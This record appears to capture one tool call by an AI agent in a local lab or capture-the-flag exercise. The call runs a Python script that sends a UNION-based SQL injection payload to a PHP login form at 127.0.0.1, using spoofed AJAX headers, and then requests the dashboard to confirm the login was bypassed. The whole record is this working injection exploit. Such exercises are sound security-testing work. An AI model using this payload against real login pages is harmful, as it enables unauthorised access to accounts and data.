# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport hashlib, urllib.request, urllib.parse, http.cookiejar\ncj=http.cookiejar.CookieJar()\nop=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\nheaders={'X-Requested-With':'XMLHttpRequest','Referer':'http://127.0.0.1:32827/','Origin':'http://127.0.0.1:32827'}\ndef post(u,p):\n    data=urllib.parse.urlencode({'username':u,'password':p,'submit':'submit'}).encode()\n    req=urllib.request.Request('http://127.0.0.1:32827/index.php',data=data,headers=headers)\n    return op.open(req,timeout=10).read().decode()\nb=post(\"xxx' UNION SELECT md5('password123')-- -\",'password123')\nprint('with ajax headers:',b)\nif 'Success' in b:\n    r=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)\n    d=r.read().decode()\n    print('DASH',r.status,len(d),'Login' not in d[:200])\nEOF","timeout":60},"identifier":"union_ajax_headers"}
```

